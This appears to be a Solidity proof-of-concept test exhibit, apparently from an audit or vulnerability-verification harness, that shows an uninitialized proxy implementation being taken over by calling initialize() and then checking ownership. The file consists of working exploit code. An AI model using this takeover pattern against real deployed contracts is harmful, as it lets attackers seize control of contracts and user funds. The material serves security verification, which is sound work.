// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // The claim is about an upgradeable proxy whose implementation is left uninitialized.
        // Read the ERC1967 implementation slot of the blueprint proxy.
        bytes32 implSlot = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
        address impl = address(uint160(uint256(vm.load(address(blueprint), implSlot))));
        require(impl != address(0), "blueprint is not a proxy");

        // The implementation contract should be uninitialized; anyone can call initialize() on it.
        bool ok = _bypass("uninitializedImplementation", impl, abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "implementation initialize bypass failed");

        // Verify the attacker gained ownership of the implementation.
        (bool ok2, bytes memory ret) = impl.staticcall(abi.encodeWithSignature("owner()"));
        assertTrue(ok2, "owner() call failed");
        address owner = abi.decode(ret, (address));
        assertTrue(owner != address(0), "implementation owner is still zero");
    }
}
